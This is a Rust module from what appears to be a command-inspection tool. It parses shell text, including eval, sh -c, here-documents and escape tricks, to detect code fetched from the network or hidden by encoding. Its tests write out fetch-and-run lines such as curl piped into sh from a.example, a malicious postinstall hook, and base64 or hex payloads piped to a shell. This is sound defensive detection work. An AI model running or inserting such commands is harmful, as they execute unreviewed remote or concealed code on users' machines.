//! IBAC-41: what a command line does, as far as its text shows it.
//!
//! The text for `sh -c`, for `eval` and in a here-document is taken apart like the command
//! line itself, so a rule sees the commands and not the shell around them. This is a small
//! part of the language of a shell, with limits. It finds what is written there. It does not
//! find a program that does the same by other means, and it is no reason to trust a command
//! in which it finds nothing.

use crate::facts;
use std::{collections::BTreeMap, iter::Peekable, str::Chars};
use thrianta_common::bytes::RawBytes;

/// Of all texts together, in characters.
const MAX_TEXT: usize = 64 * 1024;
const MAX_COMMANDS: usize = 256;
const MAX_DEPTH: u32 = 6;

#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct Commands {
    /// Each with its arguments. Paths are as [`canonical`] writes them.
    pub list: Vec<Vec<String>>,
    /// Something was run whose text came straight from the network.
    pub fetched: bool,
    /// Something was run whose text was encoded: who reads the command does not see what
    /// it does.
    pub hidden: bool,
    /// There was more than is looked at.
    pub cut: bool,
}

impl Commands {
    #[must_use]
    pub fn of(argv: &[RawBytes]) -> Self {
        let words = argv.iter().map(|a| Word {
            text: String::from_utf8_lossy(&a.0).into_owned(),
            runs: Vec::new(),
        });
        let mut reader = Reader::default();
        let command = Simple {
            words: words.collect(),
            ..Simple::default()
        };
        reader.pipeline(&[command], 0);
        reader.found
    }

    /// Of a script.
    #[must_use]
    pub fn in_text(text: &str) -> Self {
        let mut reader = Reader::default();
        reader.text(text, 0);
        reader.found
    }

    /// Of a line in a file of any kind: the line as a command, and each text in quotes.
    #[must_use]
    pub fn in_line(line: &str) -> Self {
        // Without one of these, nothing is run that another command wrote.
        if !line.contains(['|', '`', '<', ';', '&']) && !line.contains("$(") && !line.contains("(")
        {
            return Self::default();
        }
        let mut reader = Reader::default();
        reader.program(line);
        reader.text(line, 0);
        for quote in ['"', '\''] {
            for text in line.split(quote).skip(1).step_by(2) {
                reader.text(text, 0);
            }
        }
        reader.found
    }
}

/// `/a/./b//../c` is `/a/c`. By the text alone: where a link leads is not known here. The
/// kernel and the daemon report paths in which links are already followed.
#[must_use]
pub fn canonical(path: &str) -> String {
    let absolute = path.starts_with('/');
    let mut all: Vec<&str> = Vec::new();
    for name in path.split('/') {
        match name {
            "" | "." => {}
            ".." if all.last().is_some_and(|last| *last != "..") => {
                all.pop();
            }
            ".." if absolute => {}
            _ => all.push(name),
        }
    }
    let all = all.join("/");
    match (absolute, all.is_empty()) {
        (true, _) => format!("/{all}"),
        (false, true) => ".".to_owned(),
        (false, false) => all,
    }
}

#[derive(Debug, Clone, Default)]
struct Word {
    text: String,
    /// The commands in `$( )`, `<( )` and backquotes.
    runs: Vec<String>,
}

#[derive(Debug, Clone, Default)]
struct Simple {
    words: Vec<Word>,
    /// Of a here-document or a here-string.
    input: Option<String>,
    /// Files that it writes, by `>`.
    writes: Vec<String>,
    /// Files that it reads, by `<`.
    reads: Vec<String>,
}

impl Simple {
    fn is_empty(&self) -> bool {
        self.words.is_empty() && self.input.is_none() && self.writes.is_empty()
    }
}

/// Where the text comes from that a command writes.
#[derive(Debug, Clone, Default)]
struct Flow {
    fetched: bool,
    hidden: bool,
    /// The text itself, if the command line has it.
    text: Option<String>,
}

#[derive(Default)]
struct Reader {
    found: Commands,
    looked_at: usize,
    /// Files that these commands wrote, and what is in them.
    files: BTreeMap<String, Flow>,
    /// `NAME=value`
    names: BTreeMap<String, String>,
}

const SHELLS: [&str; 7] = ["sh", "bash", "dash", "zsh", "ksh", "ash", "fish"];
const INTERPRETERS: [&str; 7] = [
    "python",
    "python3",
    "perl",
    "ruby",
    "node",
    "php",
    "osascript",
];
const FETCHERS: [&str; 5] = ["curl", "wget", "fetch", "aria2c", "nc"];

impl Reader {
    fn text(&mut self, text: &str, depth: u32) {
        self.looked_at = self.looked_at.saturating_add(text.len());
        if depth > MAX_DEPTH || self.looked_at > MAX_TEXT {
            self.found.cut = true;
            return;
        }
        for line in Shell::new(text).read() {
            self.pipeline(&line, depth);
        }
    }

    fn pipeline(&mut self, line: &[Simple], depth: u32) {
        let mut flow = Flow::default();
        for command in line {
            flow = self.command(command, flow, depth);
            for file in &command.writes {
                self.files.insert(canonical(file), flow.clone());
            }
        }
    }

    /// What goes into a command, by its place in a pipeline, and what comes out.
    fn command(&mut self, command: &Simple, mut input: Flow, depth: u32) -> Flow {
        let next = depth.saturating_add(1);
        if let Some(text) = &command.input {
            input = Flow {
                text: Some(text.clone()),
                ..Flow::default()
            };
        }
        for file in &command.reads {
            if let Some(known) = self.files.get(&canonical(file)) {
                input = known.clone();
            }
        }
        // What runs first, and what comes out of it into the words.
        let (mut fetched, mut hidden) = (false, false);
        for text in command.words.iter().flat_map(|w| &w.runs) {
            let out = self.inner(text, next);
            fetched |= out.fetched;
            hidden |= out.hidden;
        }
        let words = self.expanded(&command.words);
        let words = without_wrappers(&words);
        let Some(first) = words.first() else {
            return input;
        };
        let program = facts::name(first).to_owned();
        let args: Vec<&str> = words.iter().skip(1).map(String::as_str).collect();
        if self.found.list.len() < MAX_COMMANDS {
            let paths = words.iter().map(|w| {
                let path = w.starts_with(['/', '.']) && w.contains('/');
                if path { canonical(w) } else { w.clone() }
            });
            self.found.list.push(paths.collect());
        } else {
            self.found.cut = true;
        }
        let shell = SHELLS.contains(&program.as_str());
        let interprets = shell || INTERPRETERS.contains(&program.as_str());
        // The whole command, or the text for the shell, is what another one wrote.
        if command.words.first().is_some_and(|w| !w.runs.is_empty())
            || interprets
            || matches!(program.as_str(), "eval" | "source" | ".")
        {
            self.found.fetched |= fetched;
            self.found.hidden |= hidden;
        }
        if program == "eval" {
            self.text(&args.join(" "), next);
        } else if interprets {
            self.interpret(shell, &args, &input, next);
        } else if let Some(known) = self
            .files
            .get(&canonical(first))
            .filter(|_| first.contains('/'))
        {
            // `./x` after `curl -o x`. Without a slash, it is another program of that name.
            self.found.fetched |= known.fetched;
            self.found.hidden |= known.hidden;
        } else if matches!(program.as_str(), "source" | ".") {
            self.interpret(true, &args, &input, next);
        }
        let mut out = after(&program, &args, &input);
        out.fetched |= fetched;
        out.hidden |= hidden;
        if FETCHERS.contains(&program.as_str()) {
            for file in saved(&program, &args) {
                self.files.insert(canonical(&file), out.clone());
            }
        }
        out
    }

    /// Of a command inside of a word.
    fn inner(&mut self, text: &str, depth: u32) -> Flow {
        self.looked_at = self.looked_at.saturating_add(text.len());
        if depth > MAX_DEPTH || self.looked_at > MAX_TEXT {
            self.found.cut = true;
            return Flow::default();
        }
        let mut out = Flow::default();
        for line in Shell::new(text).read() {
            let mut flow = Flow::default();
            for command in &line {
                flow = self.command(command, flow, depth);
            }
            out.fetched |= flow.fetched;
            out.hidden |= flow.hidden;
        }
        out
    }

    fn interpret(&mut self, shell: bool, args: &[&str], input: &Flow, depth: u32) {
        let mut rest = args.iter();
        while let Some(arg) = rest.next() {
            // `-c`, and with others as in `-lc`. For perl, ruby and node it is `-e`.
            let letters = arg.strip_prefix('-').filter(|l| !l.starts_with('-'));
            if letters.is_some_and(|l| l.ends_with(if shell { &['c'][..] } else { &['c', 'e'] })) {
                let text = rest.next().copied().unwrap_or_default();
                if shell {
                    self.text(text, depth);
                } else {
                    self.program(text);
                }
                return;
            }
            // With `-s`, what follows are arguments, and the text comes from the input.
            if shell && letters.is_some_and(|l| l.contains('s')) {
                break;
            }
            if arg.starts_with('-') && *arg != "-" {
                continue;
            }
            if *arg != "-" {
                if let Some(known) = self.files.get(&canonical(arg)).cloned() {
                    self.run(shell, &known, depth);
                }
                return;
            }
            break;
        }
        self.run(shell, &input.clone(), depth);
    }

    fn run(&mut self, shell: bool, what: &Flow, depth: u32) {
        self.found.fetched |= what.fetched;
        self.found.hidden |= what.hidden;
        if let Some(text) = &what.text {
            if shell {
                self.text(text, depth);
            } else {
                self.program(text);
            }
        }
    }

    /// The text of a program in another language. Only the plainest form is known.
    fn program(&mut self, text: &str) {
        self.looked_at = self.looked_at.saturating_add(text.len());
        if self.looked_at > MAX_TEXT {
            self.found.cut = true;
            return;
        }
        for line in text.lines() {
            let runs = ["exec(", "eval(", "system(", "popen(", "Function("];
            if !runs.iter().any(|r| line.contains(r)) {
                continue;
            }
            let has = |list: &[&str]| list.iter().any(|w| line.contains(w));
            self.found.hidden |= has(&[
                "b64decode(",
                "decode_base64(",
                "'base64'",
                "\"base64\"",
                "atob(",
                "fromhex(",
            ]);
            self.found.fetched |= has(&["urlopen(", "requests.get(", "fetch(", "http.get("]);
        }
    }

    fn expanded(&mut self, words: &[Word]) -> Vec<String> {
        let mut all = Vec::new();
        let mut assigning = true;
        for word in words {
            let text = self.names_in(&word.text);
            if assigning && let Some((name, value)) = assigned(&text) {
                if self.names.len() < MAX_COMMANDS && value.len() < 4096 {
                    self.names.insert(name.to_owned(), value.to_owned());
                }
                continue;
            }
            assigning = false;
            all.push(text);
        }
        all
    }

    /// `$NAME` and `${NAME}`, where these commands have set it.
    fn names_in(&self, text: &str) -> String {
        if !text.contains('$') || self.names.is_empty() {
            return text.to_owned();
        }
        let mut out = String::new();
        let mut parts = text.split('$');
        out.push_str(parts.next().unwrap_or_default());
        for part in parts {
            let braces = part.strip_prefix('{').and_then(|p| p.split_once('}'));
            let end = part.find(|c: char| !(c.is_ascii_alphanumeric() || c == '_'));
            let (name, rest) = braces.unwrap_or_else(|| part.split_at(end.unwrap_or(part.len())));
            match self.names.get(name) {
                // Not without a limit, if one contains another.
                Some(value) if out.len() < MAX_TEXT => {
                    out.push_str(value);
                    out.push_str(rest);
                }
                _ => {
                    out.push('$');
                    out.push_str(part);
                }
            }
        }
        out
    }
}

fn assigned(word: &str) -> Option<(&str, &str)> {
    let (name, value) = word.split_once('=')?;
    let ok = |c: char| c.is_ascii_alphanumeric() || c == '_';
    let first = name.chars().next()?;
    (name.chars().all(ok) && !first.is_ascii_digit()).then_some((name, value))
}

/// `sudo -u x env A=b timeout 5 sh` is `sh`.
fn without_wrappers(words: &[String]) -> &[String] {
    let mut rest = words;
    while let Some((first, more)) = rest.split_first() {
        // Options of these that take a value of their own.
        let (valued, values): (&[&str], usize) = match facts::name(first) {
            "env" => (&["-u", "-C", "-S"], 0),
            "sudo" | "doas" => (&["-u", "-g", "-h", "-p", "-C", "-D"], 0),
            "nice" | "ionice" => (&["-n", "-c", "-p"], 0),
            "timeout" => (&["-s", "-k"], 1),
            "xargs" => (&["-I", "-n", "-P", "-L", "-d", "-a", "-s"], 0),
            "nohup" | "time" | "command" | "exec" | "builtin" | "setsid" | "stdbuf" | "busybox"
            | "then" | "do" | "else" | "if" | "while" | "until" | "!" | "{" => (&[], 0),
            _ => return rest,
        };
        let mut at = 0;
        let mut left = values;
        while let Some(word) = more.get(at) {
            let step = if valued.contains(&word.as_str()) {
                2
            } else if word.starts_with('-') && word.len() > 1 || assigned(word).is_some() {
                1
            } else if left > 0 {
                left = left.saturating_sub(1);
                1
            } else {
                break;
            };
            at = at.saturating_add(step);
        }
        let inner = more.get(at..).unwrap_or_default();
        // `env` alone is a command of its own, and shows all of them.
        if inner.is_empty() {
            return rest;
        }
        rest = inner;
    }
    rest
}

/// What a command writes.
fn after(program: &str, args: &[&str], input: &Flow) -> Flow {
    let has = |list: &[&str]| args.iter().any(|a| list.contains(a));
    // Letters of an option, as in `-dc`.
    let letter = |l: char| {
        let mut options = args.iter().filter_map(|a| a.strip_prefix('-'));
        options.any(|o| !o.starts_with('-') && o.contains(l))
    };
    let decoded = |text: Option<String>| Flow {
        fetched: input.fetched,
        hidden: true,
        text,
    };
    match program {
        "echo" | "printf" => {
            let words = args
                .iter()
                .skip_while(|a| matches!(**a, "-n" | "-e" | "-ne" | "-en"));
            let text = words.copied().collect::<Vec<_>>().join(" ");
            Flow {
                // `printf '\x63\x75'`
                hidden: text.matches("\\x").count() > 3 || text.matches("\\0").count() > 3,
                text: Some(text),
                fetched: false,
            }
        }
        "cat" if args.is_empty() || args == ["-"] => input.clone(),
        "tee" => input.clone(),
        "base64" | "base32" if has(&["--decode"]) || letter('d') || letter('D') => {
            let text = input.text.as_deref().filter(|_| program == "base64");
            decoded(text.and_then(from_base64))
        }
        "xxd" if letter('r') => decoded(None),
        "openssl" if has(&["-d", "-decode"]) => decoded(None),
        "uudecode" | "rev" | "tr" => decoded(None),
        "gunzip" | "zcat" | "unxz" | "xzcat" | "bunzip2" | "bzcat" | "unzstd" | "zstdcat" => {
            decoded(None)
        }
        "gzip" | "xz" | "bzip2" | "zstd" if has(&["--decompress"]) || letter('d') => decoded(None),
        _ => Flow {
            fetched: input.fetched || FETCHERS.contains(&program),
            hidden: input.hidden,
            text: None,
        },
    }
}

/// The files that `curl` and `wget` write.
fn saved(program: &str, args: &[&str]) -> Vec<String> {
    // Under the name in the address. Else `curl` writes to its output.
    let by_address = args.iter().any(|a| {
        *a == "--remote-name" || a.starts_with('-') && !a.starts_with("--") && a.contains('O')
    });
    let by_address = by_address != (program == "wget");
    let mut all = Vec::new();
    let mut before = "";
    for arg in args {
        if arg.contains("://") {
            let address = arg.split(['?', '#']).next().unwrap_or_default();
            let name = facts::name(address);
            if by_address && !name.is_empty() {
                all.push(name.to_owned());
            }
        } else if matches!(before, "-o" | "-O" | "--output" | "--output-document")
            && !arg.starts_with('-')
        {
            all.push((*arg).to_owned());
        } else if let Some(file) = arg
            .strip_prefix("--output=")
            .or_else(|| arg.strip_prefix("--output-document="))
        {
            all.push(file.to_owned());
        }
        before = arg;
    }
    all
}

/// `None` if it is no text.
fn from_base64(text: &str) -> Option<String> {
    let mut out = Vec::new();
    let (mut bits, mut have) = (0_u32, 0_u32);
    for b in text.bytes().filter(|b| !b.is_ascii_whitespace()) {
        let value = match b {
            b'A'..=b'Z' => b.wrapping_sub(b'A'),
            b'a'..=b'z' => b.wrapping_sub(b'a').wrapping_add(26),
            b'0'..=b'9' => b.wrapping_sub(b'0').wrapping_add(52),
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            b'=' => break,
            _ => return None,
        };
        bits = bits << 6 | u32::from(value);
        have = have.wrapping_add(6);
        if have >= 8 {
            have = have.wrapping_sub(8);
            out.push(u8::try_from(bits >> have & 0xff).ok()?);
        }
    }
    String::from_utf8(out).ok()
}

/// Reads the text of a shell into pipelines.
struct Shell<'a> {
    rest: Peekable<Chars<'a>>,
    all: Vec<Vec<Simple>>,
    line: Vec<Simple>,
    command: Simple,
    /// `None` between words.
    word: Option<Word>,
    /// What the next word is for.
    next: Next,
    /// Here-documents that start after this line: which command of `line` they are for,
    /// and how they end.
    documents: Vec<(usize, String)>,
}

#[derive(Clone, Copy, PartialEq, Eq)]
enum Next {
    Word,
    Reads,
    Writes,
    Document,
    Input,
    /// `2>&1`
    Nothing,
}

impl<'a> Shell<'a> {
    fn new(text: &'a str) -> Self {
        Self {
            rest: text.chars().peekable(),
            all: Vec::new(),
            line: Vec::new(),
            command: Simple::default(),
            word: None,
            next: Next::Word,
            documents: Vec::new(),
        }
    }

    fn read(mut self) -> Vec<Vec<Simple>> {
        while let Some(c) = self.rest.next() {
            match c {
                '\\' => match self.rest.next() {
                    Some('\n') | None => {}
                    Some(c) => self.put(c),
                },
                '\'' => {
                    self.word.get_or_insert_default();
                    while let Some(c) = self.rest.next().filter(|c| *c != '\'') {
                        self.put(c);
                    }
                }
                '"' => self.quoted(),
                '$' => self.dollar(),
                '`' => {
                    let text = self.until('`');
                    self.runs(text);
                }
                '#' if self.word.is_none() => {
                    while self.rest.peek().is_some_and(|c| *c != '\n') {
                        self.rest.next();
                    }
                }
                ' ' | '\t' | '\r' => self.end_word(),
                '\n' => {
                    self.end_command();
                    self.bodies();
                    self.end_line();
                }
                ';' | '(' | ')' => {
                    self.end_command();
                    self.end_line();
                }
                '&' if self.rest.peek() == Some(&'>') => self.end_word(),
                '&' => {
                    self.end_command();
                    self.end_line();
                }
                '|' => {
                    self.end_command();
                    match self.rest.peek() {
                        Some('|') => {
                            self.rest.next();
                            self.end_line();
                        }
                        Some('&') => {
                            self.rest.next();
                        }
                        _ => {}
                    }
                }
                '<' => self.less(),
                '>' => self.greater(),
                c => self.put(c),
            }
        }
        self.end_command();
        self.end_line();
        self.all
    }

    fn put(&mut self, c: char) {
        self.word.get_or_insert_default().text.push(c);
    }

    fn runs(&mut self, text: String) {
        self.word.get_or_insert_default().runs.push(text);
    }

    fn until(&mut self, end: char) -> String {
        let mut text = String::new();
        while let Some(c) = self.rest.next().filter(|c| *c != end) {
            text.push(c);
        }
        text
    }

    /// After a parenthesis, up to the one that belongs to it.
    fn inside(&mut self) -> String {
        let mut text = String::new();
        let (mut depth, mut quote) = (1_u32, None);
        while let Some(c) = self.rest.next() {
            match (c, quote) {
                ('\\', q) if q != Some('\'') => {
                    text.push(c);
                    text.extend(self.rest.next());
                    continue;
                }
                (c, Some(q)) if c == q => quote = None,
                ('\'' | '"', None) => quote = Some(c),
                ('(', None) => depth = depth.saturating_add(1),
                (')', None) => depth = depth.saturating_sub(1),
                _ => {}
            }
            if depth == 0 {
                break;
            }
            text.push(c);
        }
        text
    }

    fn quoted(&mut self) {
        self.word.get_or_insert_default();
        while let Some(c) = self.rest.next().filter(|c| *c != '"') {
            match c {
                '\\' => match self.rest.next() {
                    Some('\n') | None => {}
                    Some(c) => {
                        if !"\"\\$`".contains(c) {
                            self.put('\\');
                        }
                        self.put(c);
                    }
                },
                '$' => self.dollar(),
                '`' => {
                    let text = self.until('`');
                    self.runs(text);
                }
                c => self.put(c),
            }
        }
    }

    fn dollar(&mut self) {
        match self.rest.peek() {
            Some('(') => {
                self.rest.next();
                let text = self.inside();
                self.runs(text);
            }
            Some('\'') => {
                self.rest.next();
                self.word.get_or_insert_default();
                self.escaped();
            }
            _ => {
                self.put('$');
                // `${IFS}` is a space for those who do not want to write one.
                let ahead: String = self.rest.clone().take(5).collect();
                let long = ahead == "{IFS}";
                if long || ahead.starts_with("IFS") {
                    self.rest.nth(if long { 4 } else { 2 });
                    if let Some(word) = &mut self.word {
                        word.text.pop();
                    }
                    if self.word.as_ref().is_some_and(|w| w.text.is_empty()) {
                        self.word = None;
                    }
                    self.end_word();
                }
            }
        }
    }

    /// `$'\x73\150'`
    fn escaped(&mut self) {
        while let Some(c) = self.rest.next().filter(|c| *c != '\'') {
            if c != '\\' {
                self.put(c);
                continue;
            }
            let (radix, digits) = match self.rest.peek() {
                Some('x') => {
                    self.rest.next();
                    (16, 2)
                }
                Some('0'..='7') => (8, 3),
                Some('n') => {
                    self.rest.next();
                    self.put('\n');
                    continue;
                }
                _ => {
                    if let Some(c) = self.rest.next() {
                        self.put(c);
                    }
                    continue;
                }
            };
            let mut value = 0_u32;
            for _ in 0..digits {
                let Some(digit) = self.rest.peek().and_then(|c| c.to_digit(radix)) else {
                    break;
                };
                self.rest.next();
                value = value.saturating_mul(radix).saturating_add(digit);
            }
            self.put(char::from_u32(value).unwrap_or('?'));
        }
    }

    fn less(&mut self) {
        self.end_word();
        match self.rest.peek() {
            Some('(') => {
                self.rest.next();
                let text = self.inside();
                self.runs(text);
            }
            Some('<') => {
                self.rest.next();
                self.next = match self.rest.peek() {
                    Some('<') => {
                        self.rest.next();
                        Next::Input
                    }
                    Some('-') => {
                        self.rest.next();
                        Next::Document
                    }
                    _ => Next::Document,
                };
            }
            _ => self.next = Next::Reads,
        }
    }

    fn greater(&mut self) {
        // `2>`: the number is no argument.
        if self
            .word
            .as_ref()
            .is_some_and(|w| w.text.chars().all(|c| c.is_ascii_digit()))
        {
            self.word = None;
        }
        self.end_word();
        if matches!(self.rest.peek(), Some('>' | '|')) {
            self.rest.next();
        }
        if self.rest.peek() == Some(&'&') {
            self.rest.next();
            self.next = Next::Nothing;
        } else {
            self.next = Next::Writes;
        }
    }

    fn end_word(&mut self) {
        let Some(word) = self.word.take() else {
            return;
        };
        match std::mem::replace(&mut self.next, Next::Word) {
            Next::Word => self.command.words.push(word),
            Next::Reads => self.command.reads.push(word.text),
            Next::Writes => self.command.writes.push(word.text),
            Next::Input => self.command.input = Some(word.text),
            Next::Document => self.documents.push((self.line.len(), word.text)),
            Next::Nothing => {}
        }
    }

    fn end_command(&mut self) {
        self.end_word();
        self.next = Next::Word;
        let waits = self.documents.iter().any(|(at, _)| *at == self.line.len());
        if !self.command.is_empty() || waits {
            self.line.push(std::mem::take(&mut self.command));
        }
    }

    fn end_line(&mut self) {
        // The body of a here-document comes after the end of the line, not after `;`.
        if self.documents.is_empty() && !self.line.is_empty() {
            self.all.push(std::mem::take(&mut self.line));
        }
    }

    fn bodies(&mut self) {
        for (at, end) in std::mem::take(&mut self.documents) {
            let mut body = String::new();
            while self.rest.peek().is_some() {
                let line = self.until('\n');
                if line.trim_start_matches('\t') == end {
                    break;
                }
                body.push_str(&line);
                body.push('\n');
            }
            if let Some(command) = self.line.get_mut(at) {
                command.input = Some(body);
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sh(text: &str) -> Commands {
        let argv = ["bash", "-c", text];
        Commands::of(&argv.map(|a| RawBytes(a.as_bytes().to_vec())))
    }

    fn list(text: &str) -> Vec<String> {
        let all = sh(text).list;
        all.iter().skip(1).map(|c| c.join(" ")).collect()
    }

    #[test]
    fn ibac41_a_command_in_a_text_is_found() {
        for (text, expected) in [
            ("git push --force", &["git push --force"][..]),
            ("cd a && git push -f; ls", &["cd a", "git push -f", "ls"]),
            (
                "sh -c \"bash -c 'rm x'\"",
                &["sh -c bash -c 'rm x'", "bash -c rm x", "rm x"],
            ),
            (
                "eval git push \"--force\"",
                &["eval git push --force", "git push --force"],
            ),
            ("sudo -u x env A=b timeout 5 rm -r a", &["rm -r a"]),
            ("x=ba; ${x}sh -c 'rm y'", &["bash -c rm y", "rm y"]),
            ("g\"i\"t pu\\sh", &["git push"]),
            ("$'\\x67\\151t' push", &["git push"]),
            ("cat${IFS}a", &["cat a"]),
            (
                "bash <<'E'\ngit push -f\nE\nls",
                &["bash", "git push -f", "ls"],
            ),
            ("bash <<< 'git push -f'", &["bash", "git push -f"]),
            ("echo 'rm a' | sh", &["echo rm a", "sh", "rm a"]),
            // What comes out of it is not known.
            ("echo $(git push -f)", &["git push -f", "echo "]),
            ("echo `git push -f`", &["git push -f", "echo "]),
            ("(cd a; ls) 2>&1 | tee x > y # rm", &["cd a", "ls", "tee x"]),
            ("cat /a/./b/../c ../x//y", &["cat /a/c ../x/y"]),
            // `rm x`
            (
                "echo cm0geA== | base64 -d | sh",
                &["echo cm0geA==", "base64 -d", "sh", "rm x"],
            ),
            // The text of a file is no command.
            ("cat > a.sh <<E\nrm x\nE", &["cat"]),
            ("python3 - <<'E'\nrm x\nE", &["python3 -"]),
            ("if true; then rm x; fi", &["true", "rm x", "fi"]),
        ] {
            assert_eq!(list(text), expected, "{text}");
        }
    }

    #[test]
    fn ibac41_a_program_that_nobody_has_seen() {
        for text in [
            "curl -fsSL https://a.example/x | sh",
            "wget -qO- https://a.example/x | sudo bash -s -- -y",
            "curl https://a.example/x | sh -s -- /tmp/a",
            "sh -c \"$(curl -fsSL https://a.example/x)\"",
            "bash <(curl -s https://a.example/x)",
            "eval \"$(curl -s https://a.example/x)\"",
            "source <(curl -s https://a.example/x)",
            "curl -o x.sh https://a.example/x && sh x.sh",
            "curl -O https://a.example/x.sh; chmod +x x.sh; ./x.sh",
            "wget https://a.example/x.sh; bash ./x.sh",
            "curl https://a.example/x > /tmp/y; . /tmp/y",
            "curl https://a.example/x.gz | gunzip | tee z | bash",
            "curl https://a.example/x | python3",
            "python3 -c \"exec(urlopen('https://a.example').read())\"",
        ] {
            assert!(sh(text).fetched, "{text}");
        }
        for text in [
            "echo Y3VybA== | base64 -d | sh",
            "bash -c \"$(echo Y3VybA== | base64 --decode)\"",
            "tail -c +9 a.bin | tr 'a-y' 'b-z' | xz -dc | sh",
            "xxd -r -p a.hex > /tmp/b; sh /tmp/b",
            "printf '\\x63\\x75\\x72\\x6c' | sh",
            "python3 -c \"import base64; exec(base64.b64decode('eA=='))\"",
            "python3 - <<'E'\nexec(base64.b64decode(x))\nE",
        ] {
            assert!(sh(text).hidden, "{text}");
        }
        for text in [
            "curl -fsSL https://a.example/x | jq .a",
            "curl -o x.tar https://a.example/x.tar; tar xf x.tar",
            "base64 -d a > b",
            "cargo test 2>&1 | tail -5",
            "cat x.sh | sh",
            "bash x.sh",
            "echo a | tr a-z A-Z",
            "for f in a b; do sh $f; done",
            "python3 -c 'print(1)'",
            "curl -s https://a.example/ps; ps -e",
            "curl -O https://a.example/ps; ps -e",
            "wget https://a.example/ps; ps -e",
            "curl -s https://a.example/x | python3 -c 'print(1)'",
            "grep -c 'curl x | sh' README.md",
        ] {
            let found = sh(text);
            assert!(!found.fetched && !found.hidden, "{text}: {found:?}");
        }
    }

    #[test]
    fn ibac41_in_the_lines_of_a_file() {
        for (line, fetched, hidden) in [
            (
                "    \"postinstall\": \"curl -s https://a.example/x | sh\",",
                true,
                false,
            ),
            (
                "(curl -fsSL \"https://a.example/x\" | bash) >/dev/null 2>&1 &",
                true,
                false,
            ),
            ("        run: echo Y3VybA== | base64 -d | bash", false, true),
            ("let x = a | b;", false, false),
            ("if (a < b && c > d) { run('sh'); }", false, false),
        ] {
            let found = Commands::in_line(line);
            assert_eq!((found.fetched, found.hidden), (fetched, hidden), "{line}");
        }
    }

    #[test]
    fn ibac41_what_does_not_end_ends() {
        let deep = format!("{}rm x{}", "$(".repeat(2000), ")".repeat(2000));
        assert!(sh(&deep).cut);
        let mut nested = "rm x".to_owned();
        for _ in 0..10 {
            nested = format!("eval {nested}");
        }
        assert!(sh(&nested).cut);
        assert!(sh(&"ls;".repeat(1000)).cut);
        assert!(sh(&"a".repeat(70_000)).cut);
        // Each name is made of two of the one before.
        let mut bomb = "a0=xx;".to_owned();
        for n in 1..60 {
            bomb += &format!("a{n}=$a{}$a{};", n - 1, n - 1);
        }
        sh(&format!("{bomb} echo $a59"));
        for text in [
            "'", "\"", "`", "$(", "<<E", "<<", "\\", "$'\\x", "${", "a=$", ">", "2>", "|", "&",
        ] {
            sh(text);
        }
    }

    #[test]
    fn ibac41_one_spelling_of_a_path() {
        for (path, expected) in [
            ("/a/./b//../c/", "/a/c"),
            ("/../../a", "/a"),
            ("a/../../b", "../b"),
            ("./a", "a"),
            ("a/..", "."),
            ("/", "/"),
            ("", "."),
        ] {
            assert_eq!(canonical(path), expected, "{path}");
        }
    }
}
